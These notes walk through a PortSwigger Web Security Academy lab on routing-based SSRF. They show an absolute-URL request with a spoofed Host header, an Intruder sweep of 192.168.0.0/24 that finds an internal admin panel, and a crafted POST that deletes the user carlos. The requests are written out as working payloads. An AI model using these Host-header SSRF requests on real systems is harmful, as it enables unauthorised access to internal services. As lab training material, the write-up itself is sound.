---
title: "SSRF via Incorrect Parsing of Request | PortSwigger"
description: >-
  SSRF via Incorrect Parsing of Request notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: globe
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# SSRF via Incorrect Parsing of Request

### SSRF via Flawed Request Parsing

{% embed URL="https://portswigger.net/web-security/host-header/exploiting/lab-host-header-SSRF-via-flawed-request-parsing" %}

This lab is vulnerable to a **SSRF based on routing**. The server misinterprets the host actually targeted by the query. The goal is to reach the internal administration panel, then delete the user **carlos**.

### Initial Observation

Edit directly the `Host` header does not work. The request remains blocked.

```http
Host: jord4n.pro
```

<figure><img src="../../.gitbook/assets/{7192E7EE-A757-4638-93B6-893D199E33D8}.png" alt=""><figcaption></figcaption></figure>

### Parsing Around

The key point here is the request format. When using an absolute **URL**, the application attempts to resolve the host indicated in the query line. The `Host` header then becomes secondary.

```html
GET https://0a4600ce03a5ed7982aa3e3c00050023.web-security-academy.net/ HTTP/2
Host: test.com
```

The answer confirms this behavior. The server is trying to reach `test.com`.

```html
<h1>
    Server Error: Gateway Timeout (3) connecting to test.com
</h1>
```

<figure><img src="../../.gitbook/assets/{A17BCF4B-3432-416A-8F3D-00F5541A022F}.png" alt=""><figcaption></figcaption></figure>

### Internal Host Discovery

We can now sweep the internal `192.168.0.0/24` range. The simplest is to use **Intruder** on the last byte.

```http
GET https://0a4600ce03a5ed7982aa3e3c00050023.web-security-academy.net/ HTTP/2
Host: 192.168.0.X
```

The `192.168.0.92` address responds with `302` code. This response indicates the presence of the administration panel.

<figure><img src="../../.gitbook/assets/{63A701A1-3BC9-49C8-847A-F7B415248FF7}.png" alt=""><figcaption></figcaption></figure>

### Removal of the User

After identifying the internal host, we open `/admin`. We then retrieve the CSRF token from the page. Simply send the deletion request to the internal host.

```http
POST https://0a4600ce03a5ed7982aa3e3c00050023.web-security-academy.net/admin/delete HTTP/2
Host: 192.168.0.92

csrf=Rrh5bY7GRvuOjDW1nTUWrIjaqAdlTvtW&username=carlos
```

The removal of **carlos** validates the lab.

<figure><img src="../../.gitbook/assets/{0CC2D30A-8DF9-4A1C-B87C-A3D10581891C}.png" alt=""><figcaption></figcaption></figure>
